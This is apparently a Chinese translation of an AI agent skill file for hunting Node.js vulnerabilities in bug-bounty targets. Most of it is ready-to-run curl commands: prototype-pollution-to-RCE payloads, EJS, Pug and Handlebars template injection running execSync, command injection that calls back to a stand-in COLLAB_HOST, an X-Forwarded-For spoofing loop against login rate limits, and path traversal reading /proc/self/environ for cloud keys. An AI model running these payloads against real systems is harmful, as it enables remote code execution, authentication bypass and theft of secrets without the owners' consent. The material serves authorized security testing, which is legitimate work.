---
name: hunt-nodejs
description: Hunt Node.js specific vulnerabilities — Prototype Pollution → RCE chains (lodash/merge/assign), Express trust proxy misconfiguration, child_process/eval injection, template engine SSTI (EJS/Pug/Handlebars), path traversal in file servers, require() injection, environment variable exfil via /proc/self/environ. Use when target runs Node.js/Express/Fastify/NestJS/Koa.
sources: hackerone_public, snyk_research, portswigger_research
report_count: 28
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-nodejs/SKILL.md](../../../../skills/hunt-nodejs/SKILL.md)

# HUNT-NODEJS —— Node.js 特有漏洞

## 皇冠明珠目标

原型污染（Prototype Pollution）在 Node.js 后端触达危险汇聚点（sink）= Critical RCE。

**最高价值利用链：**

- **原型污染 → RCE** —— 通过 `lodash.merge` / `Object.assign` 注入 `__proto__` → 受污染的原型触达 `child_process.exec` 或 `vm.runInNewContext` 汇聚点
- **Express trust proxy** —— `app.set('trust proxy', true)` 未经验证 → 攻击者设置 `X-Forwarded-For` 绕过 IP 允许列表或速率限制
- **EJS/Pug SSTI** —— 模板引擎接收用户输入 → `{{= process.mainModule.require('child_process').execSync('id') }}`
- **`child_process` 注入** —— 用户输入被插值进 shell 命令字符串 → 操作系统命令注入
- **`require()` 路径穿越** —— 攻击者控制的模块路径 → 将任意文件作为 JS 加载

---

## 攻击面信号

```
X-Powered-By: Express           Confirms Express.js
Node.js in error messages        Runtime detected
package.json exposed             Dependency list + versions
/proc/self/environ accessible    Environment variable exfil
Error stack traces with .js paths  Node.js confirmed
__proto__ in JSON accepted        Prototype pollution candidate
```

---

## 阶段 1 —— 指纹识别

```bash
# Confirm Node.js/Express
curl -sI https://$TARGET/ | grep -i "x-powered-by\|nodejs\|express"

# Check for package.json / node_modules exposure
curl -s "https://$TARGET/package.json"
curl -s "https://$TARGET/package-lock.json"
curl -s "https://$TARGET/node_modules/.package-lock.json"

# Error-based version detection
curl -s "https://$TARGET/nonexistent-path-xyz" | grep -i "node\|express\|cannot GET"
```

---

## 阶段 2 —— 原型污染检测

```bash
# JSON body injection — test if __proto__ is accepted
curl -s -X POST https://$TARGET/api/merge \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"polluted": "yes"}}'

# Constructor prototype
curl -s -X POST https://$TARGET/api/settings \
  -H "Content-Type: application/json" \
  -d '{"constructor": {"prototype": {"isAdmin": true}}}'

# URL query param injection (qs library)
curl -s "https://$TARGET/api/search?__proto__[polluted]=yes&query=test"
curl -s "https://$TARGET/api/data?constructor[prototype][admin]=1"

# Confirm pollution: does a subsequent request reflect the polluted key?
curl -s "https://$TARGET/api/me" | grep -i "polluted\|isAdmin\|admin"
```

---

## 阶段 3 —— 原型污染 → RCE 利用链

```bash
# If pollution is confirmed, attempt to reach dangerous sinks

# Sink 1: child_process via options.shell pollution
curl -s -X POST https://$TARGET/api/update \
  -H "Content-Type: application/json" \
  -d '{
    "__proto__": {
      "shell": "node",
      "NODE_OPTIONS": "--require /proc/self/fd/0",
      "env": {"NODE_OPTIONS": "--inspect=COLLAB_HOST"}
    }
  }'

# Sink 2: lodash template pollution (CVE-2021-23337)
curl -s -X POST https://$TARGET/api/render \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"sourceURL": "\nreturn process.mainModule.require(\"child_process\").execSync(\"id\").toString()//"}}'

# Sink 3: ejs template options pollution
# If EJS is used for rendering, pollute the `opts.escapeXML` or `opts.outputFunctionName`
curl -s -X POST https://$TARGET/api/template \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"outputFunctionName": "x;process.mainModule.require(\"child_process\").execSync(\"curl COLLAB_HOST/pp-rce\");x"}}'

# OOB confirmation — check Interactsh for callback
```

---

## 阶段 4 —— Express Trust Proxy 滥用

```bash
# If Express has trust proxy enabled, X-Forwarded-For is trusted
# Test: does spoofed IP bypass IP-based rate limiting or allowlist?

# Spoof IP to 127.0.0.1 (localhost bypass)
curl -s -X POST https://$TARGET/api/admin/action \
  -H "X-Forwarded-For: 127.0.0.1" \
  -H "Content-Type: application/json" \
  -d '{"action": "test"}'

# Spoof to internal IP range
curl -s -X POST https://$TARGET/api/internal \
  -H "X-Forwarded-For: 10.0.0.1" \
  -H "X-Real-IP: 10.0.0.1"

# Rate limit bypass via rotating fake IPs
for i in $(seq 1 50); do
  curl -s https://$TARGET/api/login \
    -H "X-Forwarded-For: 1.2.3.$i" \
    -d '{"email":"admin@test.com","password":"wrong"}' \
    -o /dev/null -w "$i: %{http_code}\n"
done
```

---

## 阶段 5 —— 模板引擎 SSTI（EJS / Pug / Handlebars）

```bash
# EJS SSTI — if user input reaches EJS template context
# Test basic: <%= 7*7 %> should return 49
curl -s -X POST https://$TARGET/api/render \
  -H "Content-Type: application/json" \
  -d '{"template": "<%= 7*7 %>"}'

# EJS RCE payload
curl -s -X POST https://$TARGET/api/render \
  -H "Content-Type: application/json" \
  -d '{"template": "<%= process.mainModule.require(\"child_process\").execSync(\"id\").toString() %>"}'

# Pug SSTI
curl -s -X POST https://$TARGET/api/render \
  -H "Content-Type: application/json" \
  -d '{"template": "- var x = root.process\n= x.mainModule.require(\"child_process\").execSync(\"id\")"}'

# Handlebars — prototype pollution via template
curl -s -X POST https://$TARGET/api/render \
  -H "Content-Type: application/json" \
  -d '{"template": "{{#with \"s\" as |string|}}{{#with \"e\"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub \"constructor\")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push \"return process.mainModule.require(childprocess).execSync(id)\"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}"}'
```

---

## 阶段 6 —— child_process 命令注入

```bash
# Look for endpoints that run shell commands with user input
# Signals: /api/convert, /api/exec, /api/ping, /api/scan

# Basic injection test
curl -s "https://$TARGET/api/ping?host=127.0.0.1;id"
curl -s "https://$TARGET/api/convert?file=test.pdf;curl+COLLAB_HOST/ci"
curl -s -X POST https://$TARGET/api/exec \
  -H "Content-Type: application/json" \
  -d '{"command": "ls", "args": ["&&", "curl", "COLLAB_HOST/ci"]}'

# OOB via DNS
curl -s "https://$TARGET/api/dns?host=\$(curl+COLLAB_HOST/dns-ci).example.com"
```

---

## 阶段 7 —— /proc/self/environ 外泄

```bash
# If LFI exists on Node.js app, /proc/self/environ leaks env vars
curl -s "https://$TARGET/api/file?path=/proc/self/environ"
curl -s "https://$TARGET/api/read?file=../../../../proc/self/environ"

# Also check:
curl -s "https://$TARGET/api/file?path=/proc/self/cmdline"  # full command line
curl -s "https://$TARGET/api/file?path=/proc/self/cwd"       # working directory
```

---

## 利用链表

| Node.js 发现项                   | 链接到                                 | 影响                     |
| -------------------------------- | -------------------------------------- | ------------------------ |
| 原型污染已确认                   | 寻找 RCE 汇聚点（child_process、eval） | Critical RCE             |
| Express trust proxy              | 绕过 IP 允许列表 / 速率限制            | Auth bypass / DoS bypass |
| 模板引擎中的 SSTI                | 操作系统命令执行                       | Critical RCE             |
| child_process 注入               | `id && curl COLLAB_HOST`               | Critical RCE             |
| 通过 LFI 读取 /proc/self/environ | AWS_ACCESS_KEY_ID 泄露                 | 云环境沦陷               |

---

## 验证

✅ 原型污染：未发送的键出现在后续 API 响应中
✅ RCE 利用链：收到 OOB 回调，或响应中出现 `id` 输出
✅ Trust proxy：伪造 IP 被接受，绕过速率限制或允许列表

**严重等级：**

- 原型污染 → RCE：Critical
- SSTI → RCE：Critical
- child_process 注入：Critical
- Trust proxy → 绕过速率限制：Medium
- /proc/self/environ 外泄：High（若存在云密钥）
